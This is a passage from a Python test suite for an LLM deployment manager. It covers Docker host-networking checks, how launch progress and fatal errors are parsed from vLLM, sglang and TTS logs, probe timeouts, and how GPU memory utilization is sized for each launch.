        fx.LLAMA_3_3_70B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 64
    )
    assert wait_for(lambda: manager.get(first.deployment_id).state is S.FAILED)

    manager.adapter.fail_with = None
    second = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan("spark-01"), fx.fits(), "vllm", 8192, 64,
        served_name="second",
    )

    assert wait_for(lambda: manager.get(second.deployment_id).state is S.READY), (
        manager.get(second.deployment_id).last_error
    )


def test_compose_uses_host_networking_and_restarts():
    compose = (REPO / "compose.yaml").read_text()
    settings = _uncommented(compose)
    assert "network_mode: host" in settings
    assert "restart: unless-stopped" in settings
    assert "/agent/health" in settings
    assert "/api/cluster" not in settings


def test_compose_hands_in_the_socket_and_agrees_with_the_host_on_the_cache():
    """The same two lines install.sh composes, for the people who use compose.

    A node whose compose file omits the socket joins, reports its hardware and
    then dies when its agent tries to start a container; one that mounts the cache anywhere but the
    host's own path sends the host's daemon a path that is root's home, and
    downloads every weight again where nothing can see it.
    """
    settings = _uncommented((REPO / "compose.yaml").read_text())
    assert "/var/run/docker.sock:/var/run/docker.sock" in settings
    assert "${HOME}/.cache/huggingface:${HOME}/.cache/huggingface" in settings
    assert "HF_HOME: ${HOME}/.cache/huggingface" in settings
    assert ":/root/.cache/huggingface" not in settings


def test_build_script_builds_both_architectures():
    """GB10 is arm64. Skipping it means the heterogeneous case does not work."""
    script = (REPO / "docker" / "build.sh").read_text()
    assert "linux/amd64,linux/arm64" in script
    assert "buildx" in script


@needs_docker
def test_image_refuses_bridge_networking():
    """The acceptance test for the trap: started on a bridge, the container
    exits with a message naming --network host."""
    if subprocess.run(
        ["docker", "image", "inspect", "derate/node:test"], capture_output=True
    ).returncode != 0:
        pytest.skip("build derate/node:test first: docker build -t derate/node:test .")

    proc = subprocess.run(
        ["docker", "run", "--rm", "--network", "bridge", "derate/node:test"],
        capture_output=True, text=True, timeout=120,
    )
    output = proc.stdout + proc.stderr
    assert proc.returncode != 0, output
    assert "--network host" in output
    assert "mDNS" in output


@needs_docker
def test_image_starts_on_host_networking_and_answers_agent_health():
    """docker run --network host, no configuration, working health endpoint."""
    if subprocess.run(
        ["docker", "image", "inspect", "derate/node:test"], capture_output=True
    ).returncode != 0:
        pytest.skip("build derate/node:test first: docker build -t derate/node:test .")

    name = "derate-acceptance-%d-%d" % (os.getpid(), int(time.time()))
    subprocess.run(["docker", "rm", "-f", name], capture_output=True, timeout=60)
    # Two distinct ports, so the two-port path is what gets exercised, and
    # free ones because host networking shares the host's ports -- a fixed
    # port would probe whatever else happens to be listening on it.
    ui_port, agent_port = _free_ports(2)
    started = subprocess.run(
        [
            # No --rm: the container's log is the evidence when this fails,
            # and --rm throws it away. Cleaned up in the finally below.
            # --restart is exercised through compose; it conflicts with --rm.
            "docker", "run", "-d", "--name", name,
            "--network", "host",
            "-e", "DERATE_PORT=%d" % ui_port,
            "-e", "DERATE_AGENT_PORT=%d" % agent_port,
            "derate/node:test",
        ],
        capture_output=True, text=True, timeout=120,
    )
    assert started.returncode == 0, started.stdout + started.stderr

    def logs() -> str:
        proc = subprocess.run(["docker", "logs", name], capture_output=True, text=True)
        return proc.stdout + proc.stderr

    def running() -> bool:
        proc = subprocess.run(
            ["docker", "inspect", "--format", "{{.State.Running}}", name],
            capture_output=True, text=True,
        )
        return proc.stdout.strip() == "true"

    try:
        # Our container, not something else that happens to answer. Without
        # this the probe below can pass against an unrelated listener while
        # our own container has already exited.
        assert wait_for(running, timeout=30.0), logs()

        import urllib.request

        from backend.models.deploy.health import probe as real_probe

        # /agent/health exists in both roles and lives on the agent port.
        agent_url = "http://127.0.0.1:%d" % agent_port
        assert wait_for(lambda: real_probe(agent_url, timeout=2.0)[0], timeout=60.0), logs()
        with urllib.request.urlopen("%s/agent/health" % agent_url, timeout=5) as response:
            assert json.load(response)["status"] == "ok"

        # The UI is served from the same origin as the API. No second service.
        with urllib.request.urlopen("http://127.0.0.1:%d/" % ui_port, timeout=5) as response:
            assert response.status == 200

        # Preflight confirmed host networking rather than skipping the check.
        assert "host networking confirmed" in logs()

        # /data is laid out inside the volume, so a restarted container can
        # still find what this node launched.
        listing = subprocess.run(
            ["docker", "exec", name, "sh", "-c", "ls /data"],
            capture_output=True, text=True, timeout=30,
        ).stdout
        assert "deployments" in listing

        # A restarted container re-resolves its role.
        subprocess.run(["docker", "restart", name], capture_output=True, timeout=90)
        assert wait_for(lambda: real_probe(agent_url, timeout=2.0)[0], timeout=60.0), logs()
    finally:
        subprocess.run(["docker", "rm", "-f", name], capture_output=True, timeout=60)


@needs_docker
@pytest.mark.slow
def test_image_builds_for_both_architectures():
    """GB10 is arm64, the workstation is usually amd64. An image missing one
    means the heterogeneous case does not work at all.

    Slow: a cold buildx run is minutes. Deselect with -m 'not slow'.
    """
    if subprocess.run(
        ["docker", "buildx", "version"], capture_output=True
    ).returncode != 0:
        pytest.skip("docker buildx not available")

    # Through the shipped script, so this covers the builder it creates too:
    # the default docker driver cannot do multi-platform at all.
    proc = subprocess.run(
        ["bash", str(REPO / "docker" / "build.sh")],
        capture_output=True, text=True, timeout=3600,
        env={**os.environ, "SKIP_UI": "1", "TAG": "arch-test"},
        cwd=str(REPO),
    )
    output = proc.stdout + proc.stderr
    if proc.returncode != 0:
        if "exec format error" in output or "binfmt" in output.lower():
            pytest.skip(
                "no QEMU emulation on this host; run "
                "`docker run --privileged --rm tonistiigi/binfmt --install all`"
            )
        pytest.fail(output[-4000:])
    assert "linux/amd64" in output and "linux/arm64" in output


@needs_docker
def test_image_says_which_variable_moves_a_port_collision():
    """Host networking shares the host's ports. A collision must not be a
    traceback."""
    if subprocess.run(
        ["docker", "image", "inspect", "derate/node:test"], capture_output=True
    ).returncode != 0:
        pytest.skip("build derate/node:test first: docker build -t derate/node:test .")

    import socket as _socket

    holder = _socket.socket()
    holder.setsockopt(_socket.SOL_SOCKET, _socket.SO_REUSEADDR, 1)
    holder.bind(("0.0.0.0", 0))
    holder.listen(1)
    taken = holder.getsockname()[1]
    # An unrelated listener on the UI port would make the container exit for
    # the wrong reason, so give it a free one.
    (ui_port,) = _free_ports(1)
    try:
        proc = subprocess.run(
            [
                "docker", "run", "--rm", "--network", "host",
                "-e", "DERATE_PORT=%d" % ui_port,
                "-e", "DERATE_AGENT_PORT=%d" % taken,
                "derate/node:test",
            ],
            capture_output=True, text=True, timeout=120,
        )
        output = proc.stdout + proc.stderr
        assert proc.returncode != 0
        assert "already in use" in output
        assert "DERATE_AGENT_PORT" in output
        assert "Traceback" not in output
    finally:
        holder.close()


# ---------------------------------------------------------------------------
# M-15 arbitration (orchestrator): the probe phase shares ONE absolute
# deadline, and past MAX_PROBE_WORKERS coverage rotates instead of truncating.
# ---------------------------------------------------------------------------


def _fake_probe_records(n):
    import types

    return [
        types.SimpleNamespace(
            deployment=types.SimpleNamespace(
                deployment_id="d-probe-%d" % i,
                backend_url="http://10.0.0.%d:8100/v1" % i,
                # The watch loop asks the port whether it is serving THIS name.
                served_name="probe-%d" % i,
            )
        )
        for i in range(n)
    ]


def test_concurrently_hanging_probes_share_one_absolute_deadline(tmp_path):
    """Eight probes that genuinely never return must cost ~one hard deadline,
    not eight: a serial per-thread join would accumulate k * deadline."""
    import time as _time

    def hanging_probe(backend_url, timeout=3.0, expect_model=None, api_key=None):
        _time.sleep(12)
        return True, None

    manager = make_manager(tmp_path, probe=hanging_probe)
    records = _fake_probe_records(8)
    started = _time.monotonic()
    results = manager._probe_backends(records, probe_timeout=0.5)
    elapsed = _time.monotonic() - started

    assert len(results) == 8
    for ok, detail in results.values():
        assert ok is False
        assert "did not return" in detail
    # hard deadline is probe_timeout * len(HEALTH_PATHS) = ~1s; a serial
    # join would take >= 8s. Generous margin for thread scheduling.
    assert elapsed < 4.0, "probe phase accumulated per-thread deadlines: %.2fs" % elapsed


def test_probe_rotation_covers_every_deployment_past_the_worker_cap(tmp_path, monkeypatch):
    """Past MAX_PROBE_WORKERS the window rotates: nothing is permanently
    unprobed, it is just probed every ceil(n/cap) ticks."""
    import backend.models.deploy.manager as manager_module

    probed = []

    def recording_probe(backend_url, timeout=3.0):
        probed.append(backend_url)
        return True, None

    monkeypatch.setattr(manager_module, "MAX_PROBE_WORKERS", 2)
    manager = make_manager(tmp_path, probe=recording_probe)
    records = _fake_probe_records(5)

    per_call = []
    for _ in range(3):
        results = manager._probe_backends(records, probe_timeout=1.0)
        per_call.append(set(results))

    assert all(len(ids) <= 2 for ids in per_call), "window exceeded the cap"
    covered = set().union(*per_call)
    assert covered == {r.deployment.deployment_id for r in records}, (
        "rotation must reach every deployment within ceil(n/cap) ticks"
    )


# ==========================================================================
# What a launch is doing while it is doing it.
#
# A deployment sits in LAUNCHING from the invocation until the backend
# answers, which on a first launch is twenty minutes of one unchanging word
# covering four different slow things. These are the rules that make it four.
# ==========================================================================


def test_a_launch_failure_is_explained_from_a_literal_marker():
    from backend.models.deploy import progress

    assert progress.explain_failure(
        "docker: error during connect: Post http: dial unix /var/run/docker.sock: "
        "connect: no such file or directory."
    ) == progress.DOCKER_UNREACHABLE
    assert progress.explain_failure(
        "Error: Failed to pull or locate image: x\nmanifest unknown"
    ) == progress.IMAGE_MISSING
    assert progress.explain_failure("EngineCore failed to start.") is None


def test_the_runtime_is_read_for_its_own_phases():
    """The runtime's half of the window, from the strings the image really
    prints. If vLLM changes wording, this is what notices -- which is the
    whole reason the markers are literals and not a heuristic. (The launcher's
    own phases -- pull, download -- arrive as `LaunchProgress` readings
    through `on_progress`, never parsed out of text.)
    """
    from backend.models.deploy import progress

    assert progress.from_runtime_log(
        "INFO [gpu_model_runner.py:2589] Starting to load model Qwen/Qwen3-4B-AWQ...",
        VLLM_MARKERS,
    ).phase == "loading"
    # Announces that loading finished, so it belongs to what comes next.
    assert progress.from_runtime_log("Loading weights took 12.34 seconds", VLLM_MARKERS).phase == "starting"
    assert progress.from_runtime_log(
        "INFO Capturing CUDA graphs (mixed prefill-decode, PIECEWISE)",
        VLLM_MARKERS,
    ).phase == "starting"

    # The two things that must NOT happen: a line nobody recognises does not
    # become a phase, and does not become a caption either.
    assert progress.from_runtime_log("WARNING: some unrelated tokenizer notice", VLLM_MARKERS) is None
    assert progress.from_runtime_log("", VLLM_MARKERS) is None


def test_only_the_shard_loader_reports_a_fraction():
    """The one measurement in a launch, and the newest frame of it.

    The shard bar is tqdm: its frames arrive `\\r`-separated inside one line,
    so reading the line naively reports the FIRST frame -- a launch whose bar
    is stuck at 0% for the whole load.
    """
    from backend.models.deploy import progress

    frames = (
        "Loading safetensors checkpoint shards:   0% Completed | 0/3 [00:00<?, ?it/s]\r"
        "Loading safetensors checkpoint shards:  33% Completed | 1/3 [00:01<00:02,  1.2s/it]\r"
        "Loading safetensors checkpoint shards:  67% Completed | 2/3 [00:02<00:01,  1.1s/it]"
    )
    reading = progress.from_runtime_log(frames, VLLM_MARKERS)
    assert reading.phase == "loading"
    assert reading.fraction == pytest.approx(2 / 3)

    # Every other phase measures nothing, and nothing here invents one for it.
    assert progress.from_runtime_log("Capturing CUDA graphs", VLLM_MARKERS).fraction is None
    assert progress.from_runtime_log(
        "Loading safetensors checkpoint shards: 0/0",
        VLLM_MARKERS,
    ).fraction is None


def test_the_only_estimates_are_the_ones_the_work_made_about_itself():
    """Where "3 minutes left" is allowed to come from.

    The checkpoint loader counts itself with a tqdm bar, and tqdm prints its
    own remaining time in every frame. The other steps report no total at all
    and get no estimate, because one extrapolated here is a number people
    plan around.
    """
    from backend.models.deploy import progress

    shards = progress.from_runtime_log(
        "Loading safetensors checkpoint shards:  45% Completed | 5/11 [00:12<00:14,  1.2s/it]",
        VLLM_MARKERS,
    )
    assert shards.eta_s == pytest.approx(14.0)
    assert shards.fraction == pytest.approx(5 / 11)

    # A bar with nothing to go on yet prints `?`. No estimate is not an
    # estimate of zero.
    early = progress.from_runtime_log(
        "Loading safetensors checkpoint shards:   0% Completed | 0/11 [00:00<?, ?it/s]",
        VLLM_MARKERS,
    )
    assert early.eta_s is None
    assert early.fraction == 0.0

    # And the steps that count nothing say nothing.
    assert progress.from_runtime_log("Capturing CUDA graphs", VLLM_MARKERS).eta_s is None


def test_the_launch_log_is_kept_as_it_arrives_and_bar_frames_do_not_fill_it(tmp_path):
    """The lines behind the sheet's log view, and why they are free.

    They are the same lines the phase classifier is already handed, so keeping
    them costs nothing -- and asking for them again would cost plenty, because
    the node's log follower cannot be polled. A download redraws its bar
    several times a second, so frames of one bar collapse onto each other:
    without that, a 500-line buffer is a progress bar and nothing else.
    """
    probe = FakeProbe(healthy_by_default=False)
    manager = make_manager(tmp_path, probe=probe)
    manager.adapter.launch_output = [
        "spark-01: pulling the image",
        "Fetching 16 files:   6%|#  | 1/16 [00:05<01:15, 5.0s/it]",
        "Fetching 16 files:  12%|##  | 2/16 [00:10<01:10, 5.0s/it]",
        "Fetching 16 files:  19%|### | 3/16 [00:15<01:05, 5.0s/it]",
    ]
    manager.adapter.log_tail = "INFO Starting to load model Qwen/Qwen3-30B..."
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )

    assert wait_for(
        lambda: any(
            "Starting to load model" in line
            for line in manager.log_tail(dep.deployment_id)["lines"]
        )
    )
    answer = manager.log_tail(dep.deployment_id)
    lines = answer["lines"]
    # From memory, which is what makes it safe for a screen to poll.
    assert answer["source"] == "buffer"
    # Both halves of the launch, in the order they happened: the launcher's
    # output and then the container's, which is one story to a reader.
    assert lines[-1].endswith("Starting to load model Qwen/Qwen3-30B...")
    # One bar, at its newest frame -- not three.
    frames = [line for line in lines if line.startswith("Fetching 16 files")]
    assert len(frames) == 1
    assert frames[0].lstrip().startswith("Fetching 16 files:  19%")
    manager.close()


def test_a_phase_never_walks_backwards():
    """A log tail is a window, not a stream.

    A slow poll can land after the interesting lines scrolled out of it and
    come back with an older marker. Left alone that un-ticks a step, which
    reads as something going wrong.
    """
    from backend.models.deploy import progress

    loading = progress.LaunchProgress("loading", "1/3", fraction=1 / 3)
    starting = progress.LaunchProgress("starting", "Capturing CUDA graphs")

    assert progress.advance(loading, starting) is starting
    assert progress.advance(starting, loading) is starting
    # Within a phase the newest sentence wins: "2/3" must replace "1/3".
    later = progress.LaunchProgress("loading", "2/3", fraction=2 / 3)
    assert progress.advance(loading, later) is later
    # Nothing read leaves what we had alone.
    assert progress.advance(loading, None) is loading


def test_the_manager_reports_the_phase_while_it_launches_and_stops_after(tmp_path):
    """End to end: the launcher's output, then the container log, then silence.

    The manager streams the launch output as it arrives -- the pull and the
    weights happen inside that one call -- and reads the backend's log while
    it waits for readiness. Once the deployment is serving there is no phase
    to report, because a state describes it better than a stale sentence.
    """
    probe = FakeProbe(healthy_by_default=False)
    manager = make_manager(tmp_path, probe=probe)
    manager.adapter.log_tail = (
        "INFO Starting to load model Qwen/Qwen2.5-0.5B-Instruct...\n"
        "Loading safetensors checkpoint shards:  50% Completed | 1/2 [00:01<00:01]"
    )
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )

    # Wait for the runtime to be the one talking. Before the first log read
    # lands the phase is already `loading` -- the container is up, which is
    # something we know without being told -- so waiting on the phase alone
    # would race the read this test is about.
    assert wait_for(
        lambda: manager.progress().get(dep.deployment_id, {}).get("source") == "runtime"
    )
    reported = manager.progress()[dep.deployment_id]
    assert reported["phase"] == "loading"
    # The runtime's own sentence and the runtime's own count, unedited.
    assert reported["status"].startswith("Loading safetensors checkpoint shards:")
    assert reported["fraction"] == pytest.approx(0.5)

    probe.healthy_by_default = True
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    assert dep.deployment_id not in manager.progress()
    # And the follower is shut down with it. The node follows the container's log
    # inside the container; one left running holds an exec session open on the
    # node for as long as the model is served.
    assert manager.adapter.streams, "the launch is expected to have followed a log"
    assert wait_for(lambda: all(s.closed for s in manager.adapter.streams))
    manager.close()


def test_a_runtime_that_dies_inside_a_live_container_fails_the_launch_now():
    """The thirty-minute failure this box actually produces.

    Under the launcher this replaced, a solo launch exec'd the serve command
    inside a container that slept forever. When the engine exited, the
    container stayed up: liveness said
    the workload was running, the port refused, and the ready wait spent the
    whole of READY_TIMEOUT_S on a process that has already gone. The record
    left behind said "backend did not answer within 1800s: connection
    refused"; the log said the engine refused to start because 49.56 of 121.69
    GiB were free against a 0.9 utilization target, thirty seconds in.
    """
    from backend.models.deploy import progress

    died = progress.from_runtime_log(
        "(EngineCore pid=350) ERROR 09-07 21:38:43 [core.py:1385] EngineCore "
        "failed to start.",
        VLLM_MARKERS,
    )
    assert died.fatal is True
    assert died.status.endswith("EngineCore failed to start.")

    # A death is not a step, so it is not read newest-first with the progress
    # markers and it is not held back by the ladder either. A shard count
    # printed after the traceback does not undo the traceback.
    after = progress.from_runtime_log(
        "RuntimeError: Engine core initialization failed. See root cause above.\n"
        "Loading safetensors checkpoint shards:  50% Completed | 1/2",
        VLLM_MARKERS,
    )
    assert after.fatal is True
    loading = progress.LaunchProgress("loading", "1/2", fraction=0.5)
    assert progress.advance(loading, died) is died

    # And nothing merely alarming is fatal. The bar is "this line means the
    # process is on its way out", not "this line contains the word error".
    for line in (
        "ERROR 09-07 21:38:43 [core.py:1385] Traceback (most recent call last):",
        "WARNING: Unknown vLLM environment variable detected: VLLM_BASE_DIR",
        "(APIServer pid=93) ERROR ... raise ValueError(",
    ):
        reading = progress.from_runtime_log(line, VLLM_MARKERS)
        assert reading is None or not reading.fatal, line


def test_the_tts_server_announces_its_own_death_and_the_marker_is_one_string():
    """The same thirty-minute failure, in the runtime this repository writes.

    `runtimes/tts.py` does its whole parse-load-build before `uvicorn.run`, so
    a checkpoint that does not answer the three calls, a config with no codec,
    or a `--tp 2` the server refuses all exit with no port ever bound -- and
    none of the vLLM markers above are printed by a process that is not vLLM.
    The container goes on sleeping either way.

    The marker is spelled twice on purpose: `progress.py` may not import
    `runtimes.tts` (torch and transformers are its dependencies and it runs
    inside a model container), so the copy is checked here instead of trusted.
    """
    from backend.models.deploy import progress
    from backend.models.runtimes import tts

    assert tts.FATAL_MARKER in TTS_MARKERS.fatal

    died = progress.from_runtime_log(
        "2026-09-07 21:38:43,001 ERROR derate.tts "
        + tts.FATAL_MARKER
        + "\nTraceback (most recent call last):",
        TTS_MARKERS,
    )
    assert died.fatal is True
    assert tts.FATAL_MARKER in died.status

    # The refusal this server makes on purpose reaches the same place: a
    # single-process runtime handed TP=2 exits with a sentence, and without
    # the marker that sentence sat in a log nobody read for 1800 seconds.
    refused = progress.from_runtime_log(
        "2026-09-07 21:38:43,001 ERROR derate.tts %s --tensor-parallel-size 2: "
        "this runtime runs one process on one GPU and cannot shard a "
        "checkpoint." % tts.FATAL_MARKER,
        TTS_MARKERS,
    )
    assert refused.fatal is True

    # An ordinary line from the same server is not a death. `Uvicorn running
    # on` is the opposite of one, and it is already a `starting` marker.
    alive = progress.from_runtime_log(
        "2026-09-07 21:38:43,001 INFO derate.tts loaded ArkttsModel on cuda:0",
        TTS_MARKERS,
    )
    assert alive is None or not alive.fatal


def test_sglang_announces_its_own_death_too():
    """Until 2026-09-10 this tuple had no sglang markers at all -- no sglang
    container had ever been launched on a box that could watch one die.

    A real launch of Qwen/Qwen3-0.6B against
    scitrera/dgx-spark-sglang:0.5.9-t5 crashed in `init_memory_pool` after
    weights had already loaded, and sat at `state=launching, last_error=None`
    for the full timeout: the container stayed up exactly as a solo vLLM
    launch's does, and nothing here matched a single line sglang printed.
    These are that launch's own lines, not invented ones.
    """
    from backend.models.deploy import progress

    died = progress.from_runtime_log(
        "[2026-09-10 21:18:40] Received sigquit from a child process. It "
        "usually means the child failed.",
        SGLANG_MARKERS,
    )
    assert died.fatal is True

    # Narrower and fires first when it is specifically the scheduler -- the
    # process that was actually dying in this launch -- one line above the
    # sigquit announcement above in the real log.
    scheduler_died = progress.from_runtime_log(
        "[2026-09-10 21:18:40] Scheduler hit an exception: Traceback (most "
        "recent call last):\n"
        "RuntimeError: Not enough memory. Please try to increase "
        "--mem-fraction-static. Current value: "
        "self.server_args.mem_fraction_static=0.05",
        SGLANG_MARKERS,
    )
    assert scheduler_died.fatal is True

    # An ordinary line from the same server is not a death.
    alive = progress.from_runtime_log(
        "[2026-09-10 21:18:31] Init torch distributed ends. elapsed=0.29 s",
        SGLANG_MARKERS,
    )
    assert alive is None or not alive.fatal


def test_the_tts_server_prints_the_marker_before_it_gives_up(caplog, monkeypatch):
    """Printed by `main`, not merely defined beside it.

    The constant existing is worth nothing if the failure path does not reach
    it, and the failure path is an except block around three calls -- exactly
    the kind of thing that survives a refactor by being deleted.
    """
    import logging

    from backend.models.runtimes import tts

    def _explode(self):
        raise RuntimeError("a model without a codec is not one")

    monkeypatch.setattr(tts.SpeechEngine, "load", _explode)

    argv = ["--model", "Audio8/Audio8-TTS-Preview-0.6b", "--trust-remote-code"]
    with caplog.at_level(logging.ERROR, logger="derate.tts"):
        with pytest.raises(RuntimeError):
            tts.main(argv)
    assert any(tts.FATAL_MARKER in r.getMessage() for r in caplog.records)

    # And the argv refusal, which leaves by SystemExit rather than by raising.
    caplog.clear()
    with caplog.at_level(logging.ERROR, logger="derate.tts"):
        with pytest.raises(SystemExit):
            tts.main(argv + ["--tensor-parallel-size", "2"])
    assert any(tts.FATAL_MARKER in r.getMessage() for r in caplog.records)


def test_a_config_error_before_enginecore_forks_is_also_fatal():
    """The failure that slipped past all three EngineCore markers.

    A launch whose `max_model_len` was set past the model's own
    `max_position_embeddings` never gets as far as EngineCore: pydantic
    rejects the config inside `create_engine_config`, in the API server
    process, and the traceback unwinds straight back to the CLI entrypoint's
    own `sys.exit(main())` frame. None of the three EngineCore-specific
    literals appear anywhere in it, so before this marker existed the launch
    would have watched a container that was never going to answer for the
    full readiness timeout, same as the case above.
    """
    from backend.models.deploy import progress

    died = progress.from_runtime_log(
        "(APIServer pid=93) Traceback (most recent call last):\n"
        '(APIServer pid=93)   File "/usr/local/bin/vllm", line 10, in <module>\n'
        "(APIServer pid=93)     sys.exit(main())\n"
        "(APIServer pid=93) pydantic_core._pydantic_core.ValidationError: 1 "
        "validation error for ModelConfig\n"
        "(APIServer pid=93)   Value error, User-specified max_model_len "
        "(780800) is greater than the derived max_model_len "
        "(max_position_embeddings=40960.0 or model_max_length=None in "
        "model's config.json).",
        VLLM_MARKERS,
    )
    assert died.fatal is True


def test_the_manager_stops_waiting_when_the_runtime_says_it_died(tmp_path):
    """End to end, against a container that is still up.

    `is_running` stays True the whole time -- that is the point -- so before
    the manager read the log this launch had nothing to fail on until the
    ready timeout expired half an hour later.
    """
    probe = FakeProbe(healthy_by_default=False)
    manager = make_manager(tmp_path, probe=probe, ready_timeout_s=600.0)
    manager.adapter.log_tail = (
        "(EngineCore pid=350) INFO Starting to load model Qwen/Qwen3-30B...\n"
        "(EngineCore pid=350) ERROR ValueError: Free memory on device cuda:0 "
        "(49.56/121.69 GiB) on startup is less than desired GPU memory "
        "utilization (0.9, 109.52 GiB).\n"
        "(EngineCore pid=350) ERROR EngineCore failed to start."
    )
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )

    # Seconds, against a 600s readiness budget that is still running.
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED, timeout=10.0)
    assert manager.adapter.is_running(manager.handles()[dep.deployment_id]["workload_id"])

    # The runtime's own sentence, not "backend did not answer within 600s".
    failure = manager.get(dep.deployment_id).last_error
    assert "EngineCore failed to start." in failure
    # And the memory refusal underneath it reached the calibration event,
    # which is the whole reason a fit miss is worth catching. The post-mortem
    # runs after the FAILED transition by design, so wait for it.
    assert wait_for(lambda: drain(manager.bus, ev.FIT_MISS), timeout=10.0), (
        "a startup memory refusal is a fit miss"
    )
    manager.close()


def test_the_startup_memory_refusal_is_recognised_as_a_fit_miss():
    """The most valuable telemetry this system produces, previously discarded.

    vLLM refusing to start because the pool is smaller than the utilization
    target never says "out of memory", so it was tagged an ordinary failure --
    and Agent D learned nothing from the one case its estimate is calibrated
    by. On GB10 this is the expected shape of a miss: the static ceiling says
    the model fits and the OS is sharing the same pool.
    """
    assert is_oom(
        "ValueError: Free memory on device cuda:0 (49.56/121.69 GiB) on startup "
        "is less than desired GPU memory utilization (0.9, 109.52 GiB). Decrease "
        "GPU memory utilization or reduce GPU memory used by other processes."
    )
    # Still not a catch-all for anything mentioning memory.
    assert not is_oom("INFO Available KV cache memory: 12.34 GiB")


# ==========================================================================
# What share of the GPU a launch asks for.
#
# `--gpu-memory-utilization` is a claim on the whole device, not a limit: the
# runtime refuses to start unless that share is FREE. A constant 0.90 asks for
# ninety percent of the machine for a 0.5B model, and on a node with anything
# else running it fails every time.
# ==========================================================================


def test_the_share_asked_for_is_the_share_the_plan_needs():
    """Three real failures from the development box, and what stops them.

    Each of these launches died thirty seconds in with `Free memory on device
    cuda:0 (34.26/120.56 GiB) on startup is less than desired GPU memory
    utilization (0.9, 108.51 GiB)` -- while the fit gate's own record said
    `fits`, basis `live`, 1.8 GiB predicted into 24.0 GiB usable. The gate was
    right; the flag ignored it.
    """
    from backend.contracts import DEFAULT_GUARDRAIL
    from backend.models.deploy.utilization import utilization_for

    GIB = 1024**3
    total = int(120.56 * GIB)
    free = int(34.26 * GIB)

    # The 0.5B that could not start on a machine with 34 GiB free.
    tiny = utilization_for(
        needed_bytes=int(1.8 * GIB), device_total_bytes=total, free_bytes=free
    )
    assert tiny * total < free, "must ask for less than is free, or it cannot start"
    assert tiny < DEFAULT_GUARDRAIL

    # A model that needs most of what is free still gets what it needs.
    embedding = utilization_for(
        needed_bytes=int(23.6 * GIB), device_total_bytes=total, free_bytes=free
    )
    assert embedding * total >= 23.6 * GIB, "the plan's own budget is the floor"
    assert embedding * total < free

    # And on an empty machine the guardrail is still the ceiling: this can
    # only ever ask for less than the old constant, never more.
    big = utilization_for(
        needed_bytes=int(200 * GIB), device_total_bytes=total, free_bytes=total
    )
    assert big == pytest.approx(DEFAULT_GUARDRAIL)


def test_an_unknown_reading_degrades_rather_than_refusing():
    """The rule the fit gate already follows, applied to the same question.

    A node that has not been sampled has no live total and no free figure. The
    answer is the guardrail that was there before this existed -- never a
    fraction computed against a denominator of zero, which is not a smaller
    request but an arbitrary one.
    """
    from backend.contracts import DEFAULT_GUARDRAIL
    from backend.models.deploy.utilization import MIN_UTILIZATION, utilization_for

    GIB = 1024**3
    assert utilization_for(
        needed_bytes=GIB, device_total_bytes=0, free_bytes=None
    ) == DEFAULT_GUARDRAIL
    assert utilization_for(
        needed_bytes=0, device_total_bytes=120 * GIB, free_bytes=None
    ) == DEFAULT_GUARDRAIL
    # No free reading is not a free reading of zero: the request is sized by
    # the plan and capped only by the guardrail.
    unknown = utilization_for(
        needed_bytes=int(60 * GIB), device_total_bytes=int(120 * GIB), free_bytes=None
    )
    assert 0.5 < unknown < DEFAULT_GUARDRAIL
    # A model far smaller than the floor still gets the floor, so a runtime is
    # never handed a budget with no room for a KV cache in it.
    assert utilization_for(
        needed_bytes=1024, device_total_bytes=int(120 * GIB), free_bytes=int(100 * GIB)
    ) == MIN_UTILIZATION


def test_the_launch_asks_for_what_the_node_can_actually_give(tmp_path):
    """End to end: the share that reaches the engine's command, on a busy node.

    The registry reports the node holding 100 of its 120 GiB, which is what a
    machine with a llama-server and a notebook on it looks like. The rendered
    command must ask for something that fits in the remaining 20, or the
    launch is refused by the runtime before it reads a byte of the model.
    """
    GIB = 1024**3
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    node = registry.get_node(fx.SPARK_01.node_id)
    node.memory_total = int(120 * GIB)
    node.memory_used = int(100 * GIB)

    manager = make_manager(tmp_path, registry=registry, probe=FakeProbe())
    dep = manager.launch(
        fx.QWEN3_30B_A3B,
        fx.single_node_plan(fx.SPARK_01.node_id),
        fx.fits(),
        "vllm",
        8192,
        64,
    )
    assert wait_for(lambda: manager.adapter.launches)
    argv = manager.adapter.launches[-1]
    asked = float(argv[argv.index("--gpu-memory-utilization") + 1])

    assert asked * 120 * GIB < 20 * GIB, (
        "asked for %.2f of a 120 GiB node with 20 GiB free" % asked
    )
    manager.close()
    assert dep.state is not None


def test_sglang_asks_for_a_share_of_free_memory_not_total(tmp_path):
    """The bug a real launch found, reproduced without a container.

    sglang's `--mem-fraction-static` divides by its own in-container FREE
    memory at load time, not the device's total the way vLLM's flag does --
    verified against sglang 0.5.12's own
    `model_runner_kv_cache_mixin.py::_profile_available_bytes`. A real launch
    of Qwen/Qwen3-0.6B on spark-26af, 2026-09-10 -- this fit breakdown is that
    launch's own numbers -- asked for 5% of the node's ~120.6 GiB total (the
    old, vLLM-shaped computation, and MIN_UTILIZATION's floor exactly) and
    crashed in `init_memory_pool` with "Not enough memory" right after the
    weights had already loaded. 5% of the live allocatable ~12 GiB would have
    been plenty; the fix asks for ~25% of it instead of ~5% of the total.

    Same node, same question, two runtimes: vLLM's own figure is the
    regression-net test above and is untouched; this is sglang's.
    """
    from backend.contracts import FitResult, MemoryBreakdown, Verdict

    GIB = 1024**3
    registry = FakeLiveRegistry(
        fx.SPARK_01, fx.SPARK_02, allocatable={fx.SPARK_01.node_id: int(12 * GIB)}
    )
    node = registry.get_node(fx.SPARK_01.node_id)
    # The live total and the crude memory_total - memory_used free figure a
    # node with other work on it reports -- deliberately NOT what the fix
    # should key off for sglang, to prove it does not fall back to either.
    node.memory_total = int(120.58 * GIB)
    node.memory_used = int(95.94 * GIB)

    small_fit = FitResult(
        verdict=Verdict.FITS,
        breakdown=MemoryBreakdown(
            weights=1_503_300_328,
            kv_cache=469_762_048,
            activations=50_939_392,
            comm_buffers=0,
            replicated=0,
